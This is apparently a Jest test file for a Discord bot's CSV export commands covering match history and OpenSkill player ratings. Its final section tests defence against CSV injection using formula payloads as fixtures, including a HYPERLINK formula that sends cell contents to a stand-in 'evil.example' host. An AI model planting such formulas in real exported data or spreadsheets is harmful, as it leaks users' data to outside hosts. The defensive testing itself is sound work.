/**
 * /export_matches and /export_players. The admin and leaderboard-channel checks for these commands live in
 * src/index.ts, not in the handler, and are therefore not covered here.
 */
jest.mock('../src/models', () => ({}));
jest.mock('../src/models/MatchResult', () => ({ MatchResult: { find: jest.fn() } }));
jest.mock('../src/models/Player', () => ({ Player: { find: jest.fn(), updateOne: jest.fn() } }));

import { MessageFlags, PermissionFlagsBits } from 'discord.js';
import { ordinal, rate, rating } from 'openskill';
import { exportCommands, handleExportCommand } from '../src/commands/export';
import { MatchResult } from '../src/models/MatchResult';
import { Player } from '../src/models/Player';
import { IMatchResult } from '../src/types';

const GAMEMODE = 'ctf';

const findMatches = MatchResult.find as unknown as jest.Mock;
const findPlayers = Player.find as unknown as jest.Mock;
const updatePlayer = Player.updateOne as unknown as jest.Mock;

function matchResult(
  matchId: string,
  completedAt: string,
  team1: string[],
  team2: string[],
  winningTeam: 1 | 2,
  map: string = 'ctf_5',
): IMatchResult {
  return {
    matchId,
    gamemodeId: GAMEMODE,
    queueId: 'ctf-2v2',
    winningTeam,
    map,
    teams: { team1, team2 },
    players: [...team1, ...team2],
    displayNames: {},
    startedAt: new Date(new Date(completedAt).getTime() - 600_000),
    completedAt: new Date(completedAt),
  };
}

const MATCHES: IMatchResult[] = [
  matchResult('m-1', '2026-01-02T10:00:00.000Z', ['p1', 'p2'], ['p3', 'p4'], 1),
  matchResult('m-2', '2026-01-03T11:30:00.000Z', ['p1', 'p3'], ['p2', 'p4'], 2, 'ctf, "duel"'),
  matchResult('m-3', '2026-01-04T12:00:00.000Z', ['p1'], ['p4'], 1),
];

/** Minimal RFC 4180 reader, enough to check quoting round-trips. */
function parseCsv(text: string): string[][] {
  const rows: string[][] = [];
  let row: string[] = [];
  let field = '';
  let quoted = false;
  for (let i = 0; i < text.length; i++) {
    const char = text[i];
    if (quoted) {
      if (char === '"' && text[i + 1] === '"') {
        field += '"';
        i++;
      } else if (char === '"') {
        quoted = false;
      } else {
        field += char;
      }
    } else if (char === '"') {
      quoted = true;
    } else if (char === ',') {
      row.push(field);
      field = '';
    } else if (char === '\n') {
      row.push(field);
      rows.push(row);
      row = [];
      field = '';
    } else {
      field += char;
    }
  }
  if (field !== '' || row.length > 0) {
    row.push(field);
    rows.push(row);
  }
  return rows;
}

/** Rows as objects keyed by the header line. */
function records(text: string): Array<Record<string, string>> {
  const [header, ...rows] = parseCsv(text);
  return rows.map((row) => {
    expect(row).toHaveLength(header.length);
    return Object.fromEntries(header.map((name, index) => [name, row[index]]));
  });
}

function createInteraction(commandName: string) {
  return {
    commandName,
    deferReply: jest.fn(async (_options?: any) => undefined),
    editReply: jest.fn(async (_options?: any) => undefined),
  };
}

function createGuild(members: Record<string, string>) {
  return {
    members: {
      fetch: jest.fn(async (id: string) => {
        if (!(id in members)) throw new Error('Unknown Member');
        return { displayName: members[id] };
      }),
    },
  };
}

describe('export commands', () => {
  let storedMatches: IMatchResult[];
  let storedPlayers: Array<{ discordId: string; username: string; displayName?: string }>;
  let matchSort: jest.Mock;

  beforeEach(() => {
    jest.clearAllMocks();
    storedMatches = structuredClone(MATCHES);
    storedPlayers = [
      { discordId: 'p1', username: 'alice_user', displayName: 'Alice' },
      { discordId: 'p2', username: 'bob_user' },
      { discordId: 'p4', username: 'dave_user' },
    ];

    // MatchResult.find(filter).sort(spec).lean()
    matchSort = jest.fn();
    findMatches.mockImplementation((filter: { gamemodeId: string }) => {
      const found = storedMatches.filter((match) => match.gamemodeId === filter.gamemodeId);
      matchSort.mockImplementation((spec: Record<string, 1 | -1>) => {
        const [[field, direction]] = Object.entries(spec);
        const sortedMatches = [...found].sort(
          (a: any, b: any) => (new Date(a[field]).getTime() - new Date(b[field]).getTime()) * direction,
        );
        return { lean: async () => sortedMatches };
      });
      return { sort: matchSort };
    });
    // Player.find({ discordId: { $in } }).lean()
    findPlayers.mockImplementation((filter: { discordId: { $in: string[] } }) => ({
      lean: async () => storedPlayers.filter((player) => filter.discordId.$in.includes(player.discordId)),
    }));
    updatePlayer.mockResolvedValue({ matchedCount: 1, modifiedCount: 1 });

    jest.spyOn(console, 'error').mockImplementation(() => undefined);
  });

  afterEach(() => {
    jest.restoreAllMocks();
  });

  /** Run a command and return the CSV attachment of its reply. */
  async function runExport(commandName: string, guild = createGuild({ p2: 'Bob, the "Great"' })) {
    const interaction = createInteraction(commandName);
    await handleExportCommand(interaction as any, GAMEMODE, guild as any);
    const reply = interaction.editReply.mock.calls[0][0];
    const file = reply.files?.[0];
    return {
      interaction,
      guild,
      reply,
      fileName: file?.name as string | undefined,
      csv: file ? (file.attachment as Buffer).toString('utf-8') : undefined,
    };
  }

  describe('command definitions', () => {
    test('defines export_matches and export_players without options, for administrators', () => {
      const definitions = exportCommands.map((command) => command.toJSON());

      expect(definitions.map((definition) => definition.name)).toEqual(['export_matches', 'export_players']);
      definitions.forEach((definition) => {
        expect(definition.options ?? []).toEqual([]);
        expect(definition.default_member_permissions).toBe(PermissionFlagsBits.Administrator.toString());
        expect(definition.description).not.toHaveLength(0);
      });
    });
  });

  describe('handleExportCommand', () => {
    test('defers the reply as ephemeral before doing anything else', async () => {
      const interaction = createInteraction('export_matches');
      interaction.deferReply.mockImplementation(async () => {
        expect(findMatches).not.toHaveBeenCalled();
      });

      await handleExportCommand(interaction as any, GAMEMODE, createGuild({}) as any);

      expect(interaction.deferReply).toHaveBeenCalledTimes(1);
      expect(interaction.deferReply).toHaveBeenCalledWith({ flags: MessageFlags.Ephemeral });
      expect(interaction.editReply).toHaveBeenCalledTimes(1);
    });

    test('reads the matches of the given gamemode, oldest first', async () => {
      await runExport('export_matches');

      expect(findMatches).toHaveBeenCalledWith({ gamemodeId: GAMEMODE });
      expect(matchSort).toHaveBeenCalledWith({ completedAt: 1 });
    });

    test('replies without a file when the gamemode has no matches', async () => {
      storedMatches = [];

      const { reply, guild } = await runExport('export_players');

      expect(reply.files).toBeUndefined();
      expect(reply.content).toEqual(expect.any(String));
      expect(findPlayers).not.toHaveBeenCalled();
      expect(guild.members.fetch).not.toHaveBeenCalled();
    });

    test('replies with an error text instead of throwing when the database fails', async () => {
      findMatches.mockImplementation(() => {
        throw new Error('connection lost');
      });
      const interaction = createInteraction('export_matches');

      await expect(handleExportCommand(interaction as any, GAMEMODE, createGuild({}) as any)).resolves.toBeUndefined();

      expect(interaction.editReply).toHaveBeenCalledTimes(1);
      expect(interaction.editReply.mock.calls[0][0].files).toBeUndefined();
      expect(interaction.editReply.mock.calls[0][0].content).toEqual(expect.any(String));
    });

    test('attaches one CSV file named after the export, the gamemode and the date', async () => {
      jest.useFakeTimers({ now: new Date('2026-03-04T05:06:07.000Z') });
      try {
        const matches = await runExport('export_matches');
        const players = await runExport('export_players');

        expect(matches.reply.files).toHaveLength(1);
        expect(matches.fileName).toBe('matches-ctf-2026-03-04.csv');
        expect(players.reply.files).toHaveLength(1);
        expect(players.fileName).toBe('players-ctf-2026-03-04.csv');
      } finally {
        jest.useRealTimers();
      }
    });

    // The handler only distinguishes export_matches from everything else.
    test('any other command name produces the player export', async () => {
      const { fileName, csv } = await runExport('something_else');

      expect(fileName).toMatch(/^players-/);
      expect(parseCsv(csv!)[0][0]).toBe('discordId');
    });
  });

  describe('display names', () => {
    test('uses the cached display name without asking Discord', async () => {
      const { guild, csv } = await runExport('export_players');

      expect(guild.members.fetch).not.toHaveBeenCalledWith('p1');
      expect(records(csv!).find((row) => row.discordId === 'p1')!.displayName).toBe('Alice');
    });

    test('fetches a missing display name from the guild and stores it for the next export', async () => {
      const { guild, csv } = await runExport('export_players');

      expect(guild.members.fetch).toHaveBeenCalledWith('p2');
      expect(records(csv!).find((row) => row.discordId === 'p2')!.displayName).toBe('Bob, the "Great"');
      expect(updatePlayer).toHaveBeenCalledTimes(1);
      expect(updatePlayer).toHaveBeenCalledWith({ discordId: 'p2' }, { $set: { displayName: 'Bob, the "Great"' } });
    });

    test('falls back to the stored username when the member cannot be fetched', async () => {
      const { csv } = await runExport('export_players');

      expect(records(csv!).find((row) => row.discordId === 'p4')!.displayName).toBe('dave_user');
    });

    test('falls back to the id for a player who is unknown to both the database and the guild', async () => {
      const { csv } = await runExport('export_players');

      expect(records(csv!).find((row) => row.discordId === 'p3')!.displayName).toBe('p3');
    });

    test('looks every player of the export up once', async () => {
      const { guild } = await runExport('export_matches');

      expect(findPlayers).toHaveBeenCalledTimes(1);
      expect([...findPlayers.mock.calls[0][0].discordId.$in].sort()).toEqual(['p1', 'p2', 'p3', 'p4']);
      expect(guild.members.fetch.mock.calls.map(([id]) => id).sort()).toEqual(['p2', 'p3', 'p4']);
    });

    test('still exports when storing a fetched name fails', async () => {
      updatePlayer.mockRejectedValue(new Error('write failed'));

      const { csv } = await runExport('export_players');

      expect(
        records(csv!)
          .map((row) => row.discordId)
          .sort(),
      ).toEqual(['p1', 'p2', 'p3', 'p4']);
    });

    // A failed cache write is not a failed fetch: the name Discord returned is used.
    it('keeps the name fetched from Discord when storing it fails', async () => {
      updatePlayer.mockRejectedValue(new Error('write failed'));

      const { csv } = await runExport('export_players');

      expect(records(csv!).find((row) => row.discordId === 'p2')!.displayName).toBe('Bob, the "Great"');
    });
  });

  describe('unrated tournament games', () => {
    beforeEach(() => {
      storedMatches.push({
        ...structuredClone(MATCHES[0]),
        matchId: 'unrated-1',
        completedAt: new Date('2026-02-01T10:00:00.000Z'),
        tournamentId: 't-1',
        rated: false,
      } as IMatchResult);
    });

    test('are in the match export, marked as unrated and with the id of their tournament', async () => {
      const { csv } = await runExport('export_matches');

      const row = records(csv!).find((entry) => entry.matchId === 'unrated-1')!;
      expect(row).toMatchObject({ rated: 'false', tournamentId: 't-1' });
      expect(records(csv!).filter((entry) => entry.rated === 'true')).toHaveLength(MATCHES.length);
    });

    test('are not asked for by the player export: it replays rated games only', async () => {
      await runExport('export_players');

      expect(findMatches).toHaveBeenCalledWith({ gamemodeId: GAMEMODE, rated: { $ne: false } });
    });
  });

  describe('export_matches', () => {
    test('has one header line and one line per match, each ending with a newline', async () => {
      const { csv } = await runExport('export_matches');

      expect(csv!.endsWith('\n')).toBe(true);
      expect(parseCsv(csv!)).toHaveLength(1 + MATCHES.length);
      expect(parseCsv(csv!)[0]).toEqual([
        'matchId',
        'gamemodeId',
        'queueId',
        'map',
        'winningTeam',
        'completedAt',
        'team1Count',
        'team2Count',
        'team1Ids',
        'team2Ids',
        'team1Names',
        'team2Names',
        'rated',
        'tournamentId',
      ]);
    });

    test('lists the matches oldest first with teams as ;-separated ids and names', async () => {
      storedMatches.reverse();

      const { csv } = await runExport('export_matches');

      expect(records(csv!)).toEqual([
        {
          matchId: 'm-1',
          gamemodeId: 'ctf',
          queueId: 'ctf-2v2',
          map: 'ctf_5',
          winningTeam: '1',
          completedAt: '2026-01-02T10:00:00.000Z',
          team1Count: '2',
          team2Count: '2',
          team1Ids: 'p1;p2',
          team2Ids: 'p3;p4',
          team1Names: 'Alice;Bob, the "Great"',
          team2Names: 'p3;dave_user',
          rated: 'true',
          tournamentId: '',
        },
        {
          matchId: 'm-2',
          gamemodeId: 'ctf',
          queueId: 'ctf-2v2',
          map: 'ctf, "duel"',
          winningTeam: '2',
          completedAt: '2026-01-03T11:30:00.000Z',
          team1Count: '2',
          team2Count: '2',
          team1Ids: 'p1;p3',
          team2Ids: 'p2;p4',
          team1Names: 'Alice;p3',
          team2Names: 'Bob, the "Great";dave_user',
          rated: 'true',
          tournamentId: '',
        },
        {
          matchId: 'm-3',
          gamemodeId: 'ctf',
          queueId: 'ctf-2v2',
          map: 'ctf_5',
          winningTeam: '1',
          completedAt: '2026-01-04T12:00:00.000Z',
          team1Count: '1',
          team2Count: '1',
          team1Ids: 'p1',
          team2Ids: 'p4',
          team1Names: 'Alice',
          team2Names: 'dave_user',
          rated: 'true',
          tournamentId: '',
        },
      ]);
    });

    test('quotes fields with commas, quotes or line breaks and nothing else', async () => {
      storedMatches = [matchResult('m-9', '2026-01-02T10:00:00.000Z', ['p1'], ['p2'], 1, 'two\nlines')];

      const { csv } = await runExport('export_matches');
      const dataLine = csv!.slice(csv!.indexOf('\n') + 1);

      expect(dataLine).toBe(
        'm-9,ctf,ctf-2v2,"two\nlines",1,2026-01-02T10:00:00.000Z,1,1,p1,p2,Alice,"Bob, the ""Great""",true,\n',
      );
    });

    test('only contains matches of the requested gamemode', async () => {
      storedMatches.push({ ...matchResult('other', '2026-01-05T00:00:00.000Z', ['x'], ['y'], 1), gamemodeId: 'dm' });

      const { csv } = await runExport('export_matches');

      expect(records(csv!).map((row) => row.matchId)).toEqual(['m-1', 'm-2', 'm-3']);
    });
  });

  describe('export_players', () => {
    /** The fixture rated back to back from the default prior, without decay. */
    function expectedRatings(): Map<string, { mu: number; sigma: number }> {
      const ratings = new Map<string, { mu: number; sigma: number }>();
      for (const match of MATCHES) {
        const teams = [match.teams.team1, match.teams.team2];
        const before = teams.map((team) => team.map((player) => rating(ratings.get(player))));
        const after = rate(before, { rank: match.winningTeam === 1 ? [1, 2] : [2, 1] });
        teams.forEach((team, t) => team.forEach((player, i) => ratings.set(player, after[t][i])));
      }
      return ratings;
    }

    test('has one header line and one line per player', async () => {
      const { csv } = await runExport('export_players');

      expect(csv!.endsWith('\n')).toBe(true);
      expect(parseCsv(csv!)).toHaveLength(1 + 4);
      expect(parseCsv(csv!)[0]).toEqual([
        'discordId',
        'displayName',
        'matches',
        'wins',
        'winratePercent',
        'mu',
        'sigma',
        'ordinal',
        'displayedRating',
      ]);
    });

    test('counts matches and wins per player', async () => {
      const { csv } = await runExport('export_players');
      const byId = new Map(records(csv!).map((row) => [row.discordId, row]));

      // m-1: p1,p2 beat p3,p4 - m-2: p2,p4 beat p1,p3 - m-3: p1 beats p4
      expect(
        ['p1', 'p2', 'p3', 'p4'].map((id) => [byId.get(id)!.matches, byId.get(id)!.wins, byId.get(id)!.winratePercent]),
      ).toEqual([
        ['3', '2', '66.7'],
        ['2', '2', '100.0'],
        ['2', '0', '0.0'],
        ['3', '1', '33.3'],
      ]);
    });

    test('rates the matches in order from the default prior, without decay', async () => {
      const expected = expectedRatings();

      const { csv } = await runExport('export_players');

      for (const row of records(csv!)) {
        const value = expected.get(row.discordId)!;
        expect(row.mu).toBe(value.mu.toFixed(4));
        expect(row.sigma).toBe(value.sigma.toFixed(4));
        expect(row.ordinal).toBe(ordinal(value).toFixed(4));
        // The number players see: 1000 + 20 per ordinal point.
        expect(row.displayedRating).toBe((1000 + 20 * (value.mu - 3 * value.sigma)).toFixed(0));
      }
    });

    test('is sorted by ordinal, best first', async () => {
      const { csv } = await runExport('export_players');

      const ordinals = records(csv!).map((row) => Number(row.ordinal));
      expect([...ordinals].sort((a, b) => b - a)).toEqual(ordinals);
      expect(records(csv!)[0].discordId).toBe('p2');
    });
  });

  // CSV injection: a text cell that starts with = + - @ (or tab / carriage return) is evaluated by spreadsheets.
  describe('texts that look like spreadsheet formulas', () => {
    const FORMULAS = {
      p1: '=HYPERLINK("http://evil.example/?"&A1,"click")',
      p2: '@SUM(1+1)',
      p3: '+1+1',
      p4: '-2+3',
    };

    beforeEach(() => {
      storedPlayers = [{ discordId: 'p1', username: 'alice_user', displayName: FORMULAS.p1 }];
    });

    test('get a single quote in front in the player export, with the usual quoting on top', async () => {
      const { csv } = await runExport('export_players', createGuild(FORMULAS));
      const byId = new Map(records(csv!).map((row) => [row.discordId, row.displayName]));

      expect(Object.fromEntries(byId)).toEqual({
        p1: `'${FORMULAS.p1}`,
        p2: "'@SUM(1+1)",
        p3: "'+1+1",
        p4: "'-2+3",
      });
      expect(csv).toContain(`p1,"'=HYPERLINK(""http://evil.example/?""&A1,""click"")",`);
    });

    test.each(['\tcmd', '\rcmd'])('also when the text starts with %j', async (name) => {
      const { csv } = await runExport('export_players', createGuild({ p2: name, p3: 'x', p4: 'y' }));

      expect(records(csv!).find((row) => row.discordId === 'p2')!.displayName).toBe(`'${name}`);
    });

    test('get it in every text column of the match export, and for every name of a team', async () => {
      storedMatches = [
        { ...matchResult('=m', '2026-01-02T10:00:00.000Z', ['p1', 'p2'], ['p3', '-id'], 1, '+map'), queueId: '@queue' },
      ];

      const { csv } = await runExport('export_matches', createGuild(FORMULAS));

      expect(records(csv!)).toEqual([
        {
          matchId: "'=m",
          gamemodeId: 'ctf',
          queueId: "'@queue",
          map: "'+map",
          winningTeam: '1',
          completedAt: '2026-01-02T10:00:00.000Z',
          team1Count: '2',
          team2Count: '2',
          team1Ids: 'p1;p2',
          team2Ids: "p3;'-id",
          team1Names: `'${FORMULAS.p1};'@SUM(1+1)`,
          team2Names: "'+1+1;'-id",
          rated: 'true',
          tournamentId: '',
        },
      ]);
    });

    test('leaves the numbers alone: a negative rating stays a number', async () => {
      const { csv } = await runExport('export_players', createGuild(FORMULAS));

      // p3 lost both of their matches.
      const worst = records(csv!).find((row) => row.discordId === 'p3')!;
      expect(worst.ordinal).toMatch(/^-\d+\.\d{4}$/);
      expect(Number(worst.ordinal)).toBeLessThan(0);
    });

    test('leaves ordinary names alone, also with a formula character further in', async () => {
      const { csv } = await runExport('export_players', createGuild({ p2: 'a=b', p3: 'x-y', p4: 'me@home' }));

      expect(
        records(csv!)
          .map((row) => row.displayName)
          .sort(),
      ).toEqual([`'${FORMULAS.p1}`, 'a=b', 'me@home', 'x-y'].sort());
    });
  });
});
